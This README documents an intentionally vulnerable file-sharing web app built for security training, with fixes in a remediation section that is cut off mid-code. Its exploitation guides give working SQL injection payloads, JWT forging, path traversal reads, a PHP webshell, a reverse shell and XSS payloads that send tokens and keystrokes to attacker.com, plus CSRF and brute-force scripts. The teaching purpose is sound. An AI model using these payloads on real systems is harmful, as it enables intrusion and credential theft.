![Vulnerable Web App Logo](attached_assets/logomenu_1764376566200.png)

# Vulnerable File Sharing Platform

## SECURITY WARNING

**This application is INTENTIONALLY VULNERABLE and contains critical security flaws.**

**DO NOT:**
- Deploy this application to the internet
- Use real credentials or sensitive data
- Connect to production databases
- Run without network isolation

**THIS IS FOR EDUCATIONAL PURPOSES ONLY**

---

## Table of Contents

1. [Overview](#overview)
2. [Architecture Deep Dive](#architecture-deep-dive)
3. [Database Schema](#database-schema)
4. [API Reference](#api-reference)
5. [Vulnerability Catalog](#vulnerability-catalog)
6. [Exploitation Guides](#exploitation-guides)
7. [Tools Setup](#tools-setup)
8. [Remediation Guide](#remediation-guide)
9. [Challenge Scenarios](#challenge-scenarios)

---

## Overview

### Purpose

This platform simulates a real-world file-sharing application with intentionally embedded security vulnerabilities. It is designed for:

- **Cybersecurity students** learning penetration testing
- **Developers** understanding secure coding practices
- **Security researchers** practicing exploitation techniques
- **CTF enthusiasts** looking for practice targets

### Technology Stack

| Component | Technology | Version |
|-----------|------------|---------|
| Backend Framework | FastAPI | 0.100+ |
| Database | PostgreSQL | 15+ |
| ORM | SQLAlchemy | 2.0+ |
| Template Engine | Jinja2 | 3.1+ |
| Frontend CSS | Bootstrap | 5.3 |
| Authentication | PyJWT | 2.8+ |
| ASGI Server | Uvicorn | 0.23+ |

### Default Credentials

| Account | Username | Password | Role |
|---------|----------|----------|------|
| Administrator | admin | admin123 | Admin |
| Test User | testuser | password | User |

**MD5 Hashes:**
- `admin123` → `0192023a7bbd73250516f069df18b500`
- `password` → `5f4dcc3b5aa765d61d8327deb882cf99`

---

## Architecture Deep Dive

### System Architecture Diagram

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                              CLIENT BROWSER                                  │
│  ┌─────────────────────────────────────────────────────────────────────────┐│
│  │  localStorage: { token: "eyJ...", user: {...} }                        ││
│  │  Exposed: API_KEY, API_SECRET in static/js/app.js                      ││
│  └─────────────────────────────────────────────────────────────────────────┘│
└─────────────────────────────────────────────────────────────────────────────┘
                                      │
                                      ▼ HTTP/HTTPS
┌─────────────────────────────────────────────────────────────────────────────┐
│                           FASTAPI APPLICATION                                │
│  ┌──────────────────┐  ┌──────────────────┐  ┌──────────────────┐          │
│  │   main.py        │  │  Jinja2 Templates │  │  Static Files    │          │
│  │   Entry Point    │  │  Server-side      │  │  CSS, JS         │          │
│  │   Route Config   │  │  Rendering        │  │  (Exposed Keys)  │          │
│  └──────────────────┘  └──────────────────┘  └──────────────────┘          │
│                                                                              │
│  ┌─────────────────────────────────────────────────────────────────────────┐│
│  │                         API ROUTERS                                      ││
│  │  ┌────────────┐ ┌────────────┐ ┌────────────┐ ┌────────────┐ ┌────────┐││
│  │  │ /api/auth  │ │ /api/files │ │/api/comments││ /api/admin │ │/api/   │││
│  │  │ register   │ │ upload     │ │ GET/POST   │ │ users      │ │search  │││
│  │  │ login      │ │ download   │ │ {file_id}  │ │ elevate    │ │ ?query │││
│  │  │ (MD5 hash) │ │ delete     │ │ (XSS vuln) │ │ (no auth)  │ │ (SQLi) │││
│  │  │ (weak JWT) │ │ (traversal)│ │            │ │            │ │        │││
│  │  └────────────┘ └────────────┘ └────────────┘ └────────────┘ └────────┘││
│  └─────────────────────────────────────────────────────────────────────────┘│
└─────────────────────────────────────────────────────────────────────────────┘
                                      │
                                      ▼ SQLAlchemy
┌─────────────────────────────────────────────────────────────────────────────┐
│                           POSTGRESQL DATABASE                                │
│  ┌──────────────────┐  ┌──────────────────┐  ┌──────────────────┐          │
│  │     users        │  │     files        │  │    comments      │          │
│  │  - id            │  │  - id            │  │  - id            │          │
│  │  - username      │  │  - filename      │  │  - content       │          │
│  │  - password(MD5) │  │  - filepath      │  │  - file_id (FK)  │          │
│  │  - email         │  │  - is_public     │  │  - author_id(FK) │          │
│  │  - is_admin      │  │  - owner_id (FK) │  │  - created_at    │          │
│  │  - created_at    │  │  - uploaded_at   │  │                  │          │
│  └──────────────────┘  │  - description   │  └──────────────────┘          │
│                        └──────────────────┘                                  │
└─────────────────────────────────────────────────────────────────────────────┘
                                      │
                                      ▼ File System
┌─────────────────────────────────────────────────────────────────────────────┐
│                           FILE STORAGE                                       │
│                         uploads/ directory                                   │
│                    (No type validation, no size limits)                      │
└─────────────────────────────────────────────────────────────────────────────┘
```

### Directory Structure Explained

```
vulnerable-file-sharing/
│
├── main.py                          # Application entry point
│   └── Registers all routers, configures static files and templates
│
├── backend/
│   ├── api/
│   │   ├── auth.py                  # Authentication endpoints
│   │   │   ├── POST /api/auth/register
│   │   │   ├── POST /api/auth/login
│   │   │   ├── hash_password()      # Uses MD5 (VULNERABLE)
│   │   │   ├── create_token()       # Supports "none" algorithm (VULNERABLE)
│   │   │   └── verify_token()       # No signature verification (VULNERABLE)
│   │   │
│   │   ├── files.py                 # File management endpoints
│   │   │   ├── POST /api/files/upload
│   │   │   ├── GET /api/files/{id}
│   │   │   ├── GET /api/files/{id}/info
│   │   │   ├── DELETE /api/files/{id}
│   │   │   └── GET /api/files/download/path  # Path traversal (VULNERABLE)
│   │   │
│   │   ├── comments.py              # Comment system endpoints
│   │   │   ├── GET /api/comments/{file_id}
│   │   │   └── POST /api/comments/{file_id}  # XSS possible (VULNERABLE)
│   │   │
│   │   ├── admin.py                 # Admin panel endpoints
│   │   │   ├── GET /api/admin/users          # No auth check (VULNERABLE)
│   │   │   └── POST /api/admin/elevate/{id}  # No auth check (VULNERABLE)
│   │   │
│   │   └── search.py                # Search functionality
│   │       └── GET /api/search/?query=       # SQL injection (VULNERABLE)
│   │
│   ├── database/
│   │   └── config.py                # Database connection configuration
│   │       └── DATABASE_URL from environment
│   │
│   └── models/
│       └── models.py                # SQLAlchemy ORM models
│           ├── User model
│           ├── File model
│           └── Comment model
│
├── templates/
│   ├── components/
│   │   ├── header.html              # Navigation bar, includes Bootstrap
│   │   └── footer.html              # Footer, includes app.js
│   │
│   └── pages/
│       ├── home.html                # Landing page
│       ├── login.html               # Login form with inline JS
│       ├── register.html            # Registration form
│       ├── upload.html              # File upload form
│       ├── files.html               # File listing page
│       ├── file_detail.html         # Single file view with comments (XSS)
│       ├── admin.html               # Admin panel UI
│       └── search.html              # Search interface
│
├── static/
│   ├── css/
│   │   └── style.css                # Custom styles
│   │
│   └── js/
│       └── app.js                   # Contains EXPOSED secrets (VULNERABLE)
│           ├── API_KEY = "hardcoded_api_key_abc123"
│           └── API_SECRET = "super_secret_key_12345"
│
├── uploads/                         # File storage directory
│   └── .gitkeep                     # Keeps directory in git
│
├── seed_data.py                     # Database seeding script
│   └── Creates admin and testuser accounts
│
└── README.md                        # This documentation
```

### Request Flow

```
User Request → FastAPI Router → Dependency Injection → Handler Function → Response
                    │                    │
                    │                    └── get_db() provides database session
                    │                    └── get_current_user() extracts JWT (if any)
                    │
                    └── Matches route pattern to appropriate handler
```

### Authentication Flow

```
┌─────────┐      ┌─────────────────┐      ┌──────────────────┐
│  User   │ ──── │ POST /api/auth/ │ ──── │ Verify Password  │
│ submits │      │     login       │      │ (MD5 comparison) │
│ creds   │      └─────────────────┘      └──────────────────┘
└─────────┘                                        │
                                                   ▼
┌─────────────────┐      ┌──────────────────┐     ┌───────────────┐
│ Store in        │ ◄─── │  Return JWT      │ ◄── │ Create JWT    │
│ localStorage    │      │  + User Info     │     │ (weak secret) │
└─────────────────┘      └──────────────────┘     └───────────────┘
         │
         ▼
┌─────────────────────────────────────────────────────────────────┐
│ All subsequent requests include:                                 │
│ Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...   │
└─────────────────────────────────────────────────────────────────┘
```

---

## Database Schema

### Entity Relationship Diagram

```
┌──────────────────┐       ┌──────────────────┐       ┌──────────────────┐
│      USERS       │       │      FILES       │       │    COMMENTS      │
├──────────────────┤       ├──────────────────┤       ├──────────────────┤
│ id (PK)          │───┐   │ id (PK)          │───┐   │ id (PK)          │
│ username (UNIQUE)│   │   │ filename         │   │   │ content          │
│ password (MD5)   │   │   │ filepath         │   │   │ created_at       │
│ email            │   │   │ is_public        │   │   │ file_id (FK)  ───┼───┘
│ is_admin         │   └──▶│ owner_id (FK)    │   └──▶│ author_id (FK)───┘
│ created_at       │       │ uploaded_at      │       │                  │
└──────────────────┘       │ description      │       └──────────────────┘
                           └──────────────────┘
```

### Table Definitions

**Users Table**
```sql
CREATE TABLE users (
    id SERIAL PRIMARY KEY,
    username VARCHAR UNIQUE NOT NULL,
    password VARCHAR NOT NULL,        -- Stored as MD5 hash
    email VARCHAR,
    is_admin BOOLEAN DEFAULT FALSE,
    created_at TIMESTAMP DEFAULT NOW()
);
```

**Files Table**
```sql
CREATE TABLE files (
    id SERIAL PRIMARY KEY,
    filename VARCHAR NOT NULL,
    filepath VARCHAR NOT NULL,
    is_public BOOLEAN DEFAULT TRUE,
    owner_id INTEGER REFERENCES users(id),
    uploaded_at TIMESTAMP DEFAULT NOW(),
    description TEXT
);
```

**Comments Table**
```sql
CREATE TABLE comments (
    id SERIAL PRIMARY KEY,
    content TEXT NOT NULL,            -- No sanitization (XSS vulnerable)
    file_id INTEGER REFERENCES files(id),
    author_id INTEGER REFERENCES users(id),
    created_at TIMESTAMP DEFAULT NOW()
);
```

---

## API Reference

### Authentication Endpoints

#### POST /api/auth/register

**Description:** Register a new user account.

**Request:**
```bash
curl -X POST http://localhost:5000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{
    "username": "newuser",
    "password": "mypassword",
    "email": "user@example.com"
  }'
```

**Response (200 OK):**
```json
{
  "message": "User registered successfully",
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "user": {
    "id": 3,
    "username": "newuser",
    "is_admin": false
  }
}
```

**Vulnerability:** No input validation, accepts any password length.

---

#### POST /api/auth/login

**Description:** Authenticate a user and receive a JWT token.

**Request:**
```bash
curl -X POST http://localhost:5000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{
    "username": "admin",
    "password": "admin123"
  }'
```

**Response (200 OK):**
```json
{
  "message": "Login successful",
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwiaXNfYWRtaW4iOnRydWV9.signature",
  "user": {
    "id": 1,
    "username": "admin",
    "is_admin": true
  }
}
```

**JWT Token Structure:**
```
Header:  {"alg": "HS256", "typ": "JWT"}
Payload: {"user_id": 1, "username": "admin", "is_admin": true}
Secret:  super_secret_key_12345
```

---

### File Endpoints

#### POST /api/files/upload

**Description:** Upload a file to the server.

**Request:**
```bash
curl -X POST http://localhost:5000/api/files/upload \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -F "file=@/path/to/file.txt" \
  -F "is_public=true" \
  -F "description=My file description"
```

**Vulnerability:** Accepts ANY file type including .php, .py, .exe, .sh

---

#### GET /api/files/{file_id}

**Description:** Download a file by ID.

**Request:**
```bash
curl http://localhost:5000/api/files/1 -o downloaded_file
```

**Vulnerability:** No ownership check - any user can download any file (IDOR).

---

#### GET /api/files/download/path

**Description:** Download a file by filesystem path.

**Request:**
```bash
curl "http://localhost:5000/api/files/download/path?path=/etc/passwd"
```

**Vulnerability:** Path traversal - can read any file on the filesystem.

---

#### DELETE /api/files/{file_id}

**Description:** Delete a file.

**Request:**
```bash
curl -X DELETE http://localhost:5000/api/files/1 \
  -H "Authorization: Bearer YOUR_TOKEN"
```

**Vulnerability:** No ownership check - any user can delete any file.

---

### Comment Endpoints

#### GET /api/comments/{file_id}

**Description:** Get all comments for a file.

**Response:**
```json
[
  {
    "id": 1,
    "content": "Nice file!",
    "author": "admin",
    "created_at": "2024-01-15T10:30:00"
  }
]
```

---

#### POST /api/comments/{file_id}

**Description:** Add a comment to a file.

**Request:**
```bash
curl -X POST http://localhost:5000/api/comments/1 \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"content": "<script>alert(1)</script>"}'
```

**Vulnerability:** Content is not sanitized - allows stored XSS.

---

### Admin Endpoints

#### GET /api/admin/users

**Description:** List all users in the system.

**Request:**
```bash
curl http://localhost:5000/api/admin/users \
  -H "Authorization: Bearer ANY_TOKEN"
```

**Response:**
```json
[
  {
    "id": 1,
    "username": "admin",
    "email": "admin@vulnapp.com",
    "is_admin": true,
    "created_at": "2024-01-15T00:00:00"
  },
  {
    "id": 2,
    "username": "testuser",
    "email": "test@vulnapp.com",
    "is_admin": false,
    "created_at": "2024-01-15T00:00:00"
  }
]
```

**Vulnerability:** No admin check - any authenticated user can access.

---

#### POST /api/admin/elevate/{user_id}

**Description:** Elevate a user to admin privileges.

**Request:**
```bash
curl -X POST http://localhost:5000/api/admin/elevate/2 \
  -H "Authorization: Bearer ANY_TOKEN"
```

**Response:**
```json
{
  "message": "User testuser elevated to admin"
}
```

**Vulnerability:** No admin check - any authenticated user can elevate themselves.

---

### Search Endpoint

#### GET /api/search/?query=

**Description:** Search for files by name or description.

**Request:**
```bash
curl "http://localhost:5000/api/search/?query=document"
```

**Response:**
```json
[
  {
    "id": 1,
    "filename": "document.pdf",
    "description": "Important document",
    "owner_id": 1
  }
]
```

**Vulnerability:** SQL injection - query is concatenated directly into SQL.

---

## Vulnerability Catalog

### Summary Table

| ID | Vulnerability | OWASP Category | Severity | Location |
|----|---------------|----------------|----------|----------|
| V01 | SQL Injection | A03:2021 Injection | CRITICAL | /api/search |
| V02 | Weak Password Hashing (MD5) | A02:2021 Crypto | HIGH | auth.py |
| V03 | JWT None Algorithm | A07:2021 Auth | CRITICAL | auth.py |
| V04 | JWT No Signature Verification | A07:2021 Auth | CRITICAL | auth.py |
| V05 | Hardcoded Secrets | A02:2021 Crypto | HIGH | auth.py, app.js |
| V06 | No Token Expiration | A07:2021 Auth | MEDIUM | auth.py |
| V07 | IDOR File Access | A01:2021 Access | HIGH | files.py |
| V08 | IDOR File Delete | A01:2021 Access | HIGH | files.py |
| V09 | Path Traversal | A01:2021 Access | CRITICAL | files.py |
| V10 | Unrestricted File Upload | A04:2021 Design | HIGH | files.py |
| V11 | Stored XSS | A03:2021 Injection | HIGH | comments.py |
| V12 | Broken Admin Access | A01:2021 Access | CRITICAL | admin.py |
| V13 | Privilege Escalation | A01:2021 Access | CRITICAL | admin.py |
| V14 | Missing CSRF Protection | A01:2021 Access | MEDIUM | All endpoints |
| V15 | Missing Rate Limiting | A04:2021 Design | MEDIUM | All endpoints |
| V16 | Sensitive Data in Frontend | A02:2021 Crypto | HIGH | app.js |
| V17 | Information Disclosure | A01:2021 Access | LOW | Error messages |

---

## Exploitation Guides

### V01: SQL Injection in Search

**Vulnerability Location:** `backend/api/search.py`

**Vulnerable Code:**
```python
sql = f"SELECT id, filename, description, owner_id FROM files 
        WHERE filename LIKE '%{query}%' OR description LIKE '%{query}%'"
```

**Step-by-Step Exploitation:**

**Step 1: Confirm SQL Injection Exists**
```bash
# Normal search
curl "http://localhost:5000/api/search/?query=test"
# Response: [] (empty if no files match)

# SQL injection test - always true condition
curl "http://localhost:5000/api/search/?query=' OR '1'='1"
# Response: Returns ALL files (if any exist)
```

**Step 2: Determine Column Count**
```bash
# The original query returns 4 columns: id, filename, description, owner_id
# We need to match this in our UNION
curl "http://localhost:5000/api/search/?query=' UNION SELECT 1,2,3,4-- "
# Response: [{"id": 1, "filename": "2", "description": "3", "owner_id": 4}]
```

**Step 3: Extract User Credentials**
```bash
curl "http://localhost:5000/api/search/?query=' UNION SELECT id, username, password, email FROM users-- "
```

**Expected Response:**
```json
[
  {"id": 1, "filename": "admin", "description": "0192023a7bbd73250516f069df18b500", "owner_id": "admin@vulnapp.com"},
  {"id": 2, "filename": "testuser", "description": "5f4dcc3b5aa765d61d8327deb882cf99", "owner_id": "test@vulnapp.com"}
]
```

**Step 4: Enumerate Database Tables**
```bash
curl "http://localhost:5000/api/search/?query=' UNION SELECT table_name, table_schema, table_type, null FROM information_schema.tables WHERE table_schema='public'-- "
```

**Step 5: Extract Column Names**
```bash
curl "http://localhost:5000/api/search/?query=' UNION SELECT column_name, data_type, table_name, null FROM information_schema.columns WHERE table_name='users'-- "
```

**Automated Exploitation with SQLMap:**
```bash
sqlmap -u "http://localhost:5000/api/search/?query=test" \
  --dbms=postgresql \
  --dump-all \
  --batch
```

---

### V02-V06: JWT and Authentication Exploits

**V02: Cracking MD5 Password Hashes**

After extracting hashes via SQL injection:
```bash
# Using hashcat
echo "0192023a7bbd73250516f069df18b500" > hash.txt
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt

# Using online tools
# Visit: https://crackstation.net/
# Paste hash: 0192023a7bbd73250516f069df18b500
# Result: admin123
```

**V03: JWT None Algorithm Attack**

```python
import base64
import json

# Create a token with "none" algorithm (no signature)
header = {"alg": "none", "typ": "JWT"}
payload = {"user_id": 1, "username": "admin", "is_admin": True}

# Base64 encode
header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip('=')
payload_b64 = base64.urlsafe_b64encode(json.dumps(payload).encode()).decode().rstrip('=')

# Construct token with empty signature
token = f"{header_b64}.{payload_b64}."
print(f"Forged Token: {token}")

# Use it:
# curl -H "Authorization: Bearer {token}" http://localhost:5000/api/admin/users
```

**Output:**
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwiaXNfYWRtaW4iOnRydWV9.
```

**V05: Using Exposed Secret to Forge JWT**

```python
import jwt

# Secret found in static/js/app.js
SECRET = "super_secret_key_12345"

# Create admin token
payload = {
    "user_id": 999,
    "username": "hacker",
    "is_admin": True
}

token = jwt.encode(payload, SECRET, algorithm="HS256")
print(f"Forged Admin Token: {token}")
```

**Using the Forged Token:**
```bash
curl http://localhost:5000/api/admin/users \
  -H "Authorization: Bearer YOUR_FORGED_TOKEN"
```

---

### V07-V08: IDOR Exploits

**Exploit: Access Private Files**

```bash
# Login as testuser
TOKEN=$(curl -s -X POST http://localhost:5000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password"}' | jq -r .token)

# Try to access file ID 1 (belongs to admin)
curl http://localhost:5000/api/files/1 -o stolen_file.txt

# Try to delete admin's file
curl -X DELETE http://localhost:5000/api/files/1 \
  -H "Authorization: Bearer $TOKEN"
```

**Enumeration Script:**
```bash
#!/bin/bash
# Enumerate all files by ID
for i in $(seq 1 100); do
  response=$(curl -s -o /dev/null -w "%{http_code}" \
    http://localhost:5000/api/files/$i/info)
  if [ "$response" == "200" ]; then
    echo "Found file ID: $i"
    curl -s http://localhost:5000/api/files/$i/info
  fi
done
```

---

### V09: Path Traversal

**Step-by-Step:**

```bash
# Read /etc/passwd
curl "http://localhost:5000/api/files/download/path?path=/etc/passwd"

# Read application source code
curl "http://localhost:5000/api/files/download/path?path=main.py"
curl "http://localhost:5000/api/files/download/path?path=backend/api/auth.py"
curl "http://localhost:5000/api/files/download/path?path=seed_data.py"

# Read environment variables (if .env exists)
curl "http://localhost:5000/api/files/download/path?path=.env"

# Traverse directories
curl "http://localhost:5000/api/files/download/path?path=../../../etc/passwd"
```

**Interesting Files to Target:**
- `/etc/passwd` - User list
- `/etc/shadow` - Password hashes (requires root)
- `/proc/self/environ` - Environment variables
- `main.py` - Application entry point
- `backend/api/auth.py` - Contains JWT secret
- `seed_data.py` - Contains default passwords

---

### V10: Unrestricted File Upload

**Upload Malicious Files:**

```bash
# Create a PHP webshell
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Upload it
curl -X POST http://localhost:5000/api/files/upload \
  -H "Authorization: Bearer $TOKEN" \
  -F "file=@shell.php" \
  -F "is_public=true"

# Create a Python reverse shell
cat > reverse.py << 'EOF'
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("attacker.com",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
subprocess.call(["/bin/sh","-i"])
EOF

curl -X POST http://localhost:5000/api/files/upload \
  -H "Authorization: Bearer $TOKEN" \
  -F "file=@reverse.py"
```

---

### V11: Stored XSS

**Basic XSS:**
```bash
# Simple alert
curl -X POST http://localhost:5000/api/comments/1 \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"content": "<script>alert(\"XSS\")</script>"}'
```

**Cookie Stealing:**
```bash
# Steal cookies/tokens
curl -X POST http://localhost:5000/api/comments/1 \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "content": "<script>new Image().src=\"http://attacker.com/steal?token=\"+localStorage.getItem(\"token\")</script>"
  }'
```

**Keylogger:**
```bash
curl -X POST http://localhost:5000/api/comments/1 \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "content": "<script>document.onkeypress=function(e){new Image().src=\"http://attacker.com/log?key=\"+e.key}</script>"
  }'
```

**Phishing Form:**
```bash
curl -X POST http://localhost:5000/api/comments/1 \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "content": "<form action=\"http://attacker.com/phish\" method=\"POST\"><input name=\"password\" placeholder=\"Re-enter password\" type=\"password\"><button>Submit</button></form>"
  }'
```

---

### V12-V13: Broken Access Control & Privilege Escalation

**Step 1: Register as Normal User**
```bash
curl -X POST http://localhost:5000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"password","email":"attacker@evil.com"}'
```

**Step 2: Extract Token**
```bash
TOKEN="YOUR_TOKEN_FROM_RESPONSE"
```

**Step 3: View All Users (Should Require Admin)**
```bash
curl http://localhost:5000/api/admin/users \
  -H "Authorization: Bearer $TOKEN"
```

**Step 4: Elevate Yourself to Admin**
```bash
# First, find your user ID from the users list (e.g., ID 3)
curl -X POST http://localhost:5000/api/admin/elevate/3 \
  -H "Authorization: Bearer $TOKEN"
```

**Step 5: Verify Admin Access**
```bash
# Login again to get new token with is_admin: true
curl -X POST http://localhost:5000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"password"}'
```

---

### V14: CSRF Attack

**Create Malicious HTML Page:**
```html
<!DOCTYPE html>
<html>
<head><title>Free Gift Card!</title></head>
<body>
  <h1>Congratulations! You won a $100 gift card!</h1>
  <p>Click below to claim:</p>
  
  <!-- Hidden form that elevates attacker to admin -->
  <form id="csrf" action="http://localhost:5000/api/admin/elevate/3" method="POST">
    <input type="hidden" name="x" value="y">
  </form>
  
  <!-- Auto-submit via JavaScript -->
  <script>
    // If user is logged in, their session will be used
    fetch('http://localhost:5000/api/admin/elevate/3', {
      method: 'POST',
      credentials: 'include'
    });
  </script>
  
  <button onclick="alert('Gift card code: FAKE123')">Claim Now</button>
</body>
</html>
```

---

### V15: Brute Force Attack (No Rate Limiting)

**Password Brute Force Script:**
```python
import requests
import sys

url = "http://localhost:5000/api/auth/login"
username = "admin"

# Common passwords list
passwords = [
    "password", "123456", "admin", "admin123", "root",
    "letmein", "welcome", "monkey", "dragon", "master"
]

for password in passwords:
    response = requests.post(url, json={
        "username": username,
        "password": password
    })
    
    if response.status_code == 200:
        print(f"[+] SUCCESS! Password: {password}")
        print(f"[+] Token: {response.json()['token']}")
        sys.exit(0)
    else:
        print(f"[-] Failed: {password}")

print("[-] Password not found in list")
```

**Using Hydra:**
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  localhost http-post-form \
  "/api/auth/login:{\"username\":\"\^USER\^\",\"password\":\"\^PASS\^\"}:Invalid"
```

---

## Tools Setup

### Required Tools

| Tool | Purpose | Installation |
|------|---------|--------------|
| curl | HTTP requests | Pre-installed on most systems |
| jq | JSON parsing | `apt install jq` |
| Burp Suite | Proxy & testing | [Download](https://portswigger.net/burp) |
| SQLMap | SQL injection | `apt install sqlmap` |
| Hashcat | Password cracking | `apt install hashcat` |
| Python | Scripting | Pre-installed |
| Postman | API testing | [Download](https://www.postman.com/) |

### Burp Suite Configuration

1. **Start Burp Suite** and go to Proxy → Options
2. **Configure browser** to use proxy `127.0.0.1:8080`
3. **Import CA certificate** for HTTPS interception
4. **Enable interception** and browse the application

**Useful Burp Extensions:**
- JWT Editor - For manipulating JWT tokens
- Active Scan++ - Enhanced vulnerability scanning
- Logger++ - Request/response logging

### Python Environment Setup

```bash
# Create virtual environment
python -m venv venv
source venv/bin/activate

# Install required packages
pip install requests pyjwt

# Create exploit script template
cat > exploit.py << 'EOF'
import requests
import jwt

BASE_URL = "http://localhost:5000"
SECRET = "super_secret_key_12345"

def login(username, password):
    r = requests.post(f"{BASE_URL}/api/auth/login", 
                     json={"username": username, "password": password})
    return r.json().get("token")

def forge_admin_token():
    return jwt.encode(
        {"user_id": 1, "username": "admin", "is_admin": True},
        SECRET,
        algorithm="HS256"
    )

if __name__ == "__main__":
    # Your exploit code here
    pass
EOF
```

---

## Remediation Guide

### V01: Fix SQL Injection

**Vulnerable:**
```python
sql = f"SELECT * FROM files WHERE filename LIKE '%{query}%'"
result = db.execute(text(sql))
```

**Secure:**
```python
from sqlalchemy import text

sql = text("SELECT * FROM files WHERE filename LIKE :query")
result = db.execute(sql, {"query": f"%{query}%"})
```

**Or use ORM:**
```python
files = db.query(File).filter(
    File.filename.ilike(f"%{query}%")
).all()
```

---

### V02: Fix Password Hashing

**Vulnerable:**
```python
import hashlib
def hash_password(password):
    return hashlib.md5(password.encode()).hexdigest()
```

**Secure:**
```python
from passlib.hash import bcrypt

def hash_password(password):
    return bcrypt.hash(password)

def verify_password(password, hashed):
    return bcrypt.verify(password, hashed)
```

---

### V03-V06: Fix JWT Implementation

**Vulnerable:**
```python
SECRET_KEY = "super_secret_key_12345"  # Hardcoded!

def verify_token(token):
    return jwt.decode(token, SECRET_KEY, 
                     algorithms=["HS256", "none"],  # Accepts "none"!
                     options={"verify_signature": False})  # No verification!
```

**Secure:**
```python
import os
from datetime import datetime, timedelta

SECRET_KEY = os.environ.get("JWT_SECRET_KEY")  # From environment

def create_token(user_id, username, is_admin):
    payload = {
        "user_id": user_id,
        "username": username,
        "is_admin": is_admin,
        "exp": datetime.utcnow() + timedelta(hours=1),  # Expiration!
        "iat": datetime.utcnow()
    }
    return jwt.encode(payload, SECRET_KEY, algorithm="HS256")

def verify_token(token):
    try:
        return jwt.decode(token, SECRET_KEY, 
                         algorithms=["HS256"],  # Only HS256!
                         options={"verify_signature": True})  # Verify!
    except jwt.ExpiredSignatureError:
        raise HTTPException(401, "Token expired")
    except jwt.InvalidTokenError:
        raise HTTPException(401, "Invalid token")
```

---

### V07-V08: Fix IDOR

**Vulnerable:**
```python
@router.get("/{file_id}")
async def get_file(file_id: int, db: Session = Depends(get_db)):
    file = db.query(File).filter(File.id == file_id).first()
    return FileResponse(file.filepath)  # No ownership check!
```

**Secure:**
```python
@router.get("/{file_id}")
async def get_file(file_id: int, 
                   current_user: User = Depends(get_current_user),
                   db: Session = Depends(get_db)):
    file = db.query(File).filter(File.id == file_id).first()
    
    if not file:
        raise HTTPException(404, "File not found")
    
    # Check ownership or public access
    if not file.is_public and file.owner_id != current_user.id:
        raise HTTPException(403, "Access denied")
    
    return FileResponse(file.filepath)
```

---

### V09: Fix Path Traversal

**Vulnerable:**
```python
@router.get("/download/path")
async def download_by_path(path: str):
    if os.path.exists(path):
        return FileResponse(path)  # Arbitrary file access!
```

**Secure:**
```python
import os

UPLOAD_DIR = os.path.abspath("uploads")

@router.get("/download/path")
async def download_by_path(path: str):
    # Normalize the path
    full_path = os.path.abspath(os.path.join(UPLOAD_DIR, path))
    
    # Ensure it's within UPLOAD_DIR
    if not full_path.startswith(UPLOAD_DIR):
        raise HTTPException(403, "Access denied")
    
    if not os.path.exists(full_path):
        raise HTTPException(404, "File not found")
    
    return FileResponse(full_path)
```

---

### V10: Fix File Upload

**Vulnerable:**
```python
@router.post("/upload")
async def upload_file(file: UploadFile = File(...)):
    file_path = os.path.join(UPLOAD_DIR, file.filename)  # No validation!
    with open(file_path, "wb") as f:
        shutil.copyfileobj(file.file, f)
```

**Secure:**
```python
import uuid
import magic  # pip install python-magic

ALLOWED_EXTENSIONS = {'.txt', '.pdf', '.png', '.jpg', '.gif'}
MAX_FILE_SIZE = 10 * 1024 * 1024  # 10MB

@router.post("/upload")
async def upload_file(file: UploadFile = File(...)):
    # Check file size
    content = await file.read()
    if len(content) > MAX_FILE_SIZE:
        raise HTTPException(413, "File too large")
    
    # Check extension
    ext = os.path.splitext(file.filename)[1].lower()
    if ext not in ALLOWED_EXTENSIONS:
        raise HTTPException(400, f"File type {ext} not allowed")
    
    # Check actual file type (magic bytes)
    mime_type = magic.from_buffer(content, mime=True)
    allowed_mimes = {'text/plain', 'application/pdf', 'image/png', 'image/jpeg', 'image/gif'}
    if mime_type not in allowed_mimes:
        raise HTTPException(400, "Invalid file content")
    
    # Generate random filename
    safe_filename = f"{uuid.uuid4().hex}{ext}"
    file_path = os.path.join(UPLOAD_DIR, safe_filename)
    
    with open(file_path, "wb") as f:
        f.write(content)
```

---

### V11: Fix XSS

**Vulnerable (Jinja2 Template):**
```html
<div>${comment.content}</div>  <!-- innerHTML in JavaScript -->
```

**Secure:**
```html
<!-- Use Jinja2's automatic escaping -->
<div>{{ comment.content }}</div>

<!-- Or explicitly escape -->
<div>{{ comment.content | e }}</div>
```

**JavaScript Fix:**
```javascript
// Vulnerable
element.innerHTML = comment.content;

// Secure - use textContent
element.textContent = comment.content;

// Or sanitize with DOMPurify
element.innerHTML = DOMPurify.sanitize(comment.content);
```

---

### V12-V13: Fix Access Control

**Vulnerable:**
```python
@router.get("/users")
async def get_all_users(db: Session = Depends(get_db)):
    return db.query(User).all()  # No auth check!
```

**Secure:**
```python
def get_admin_user(authorization: str = Header(None), 
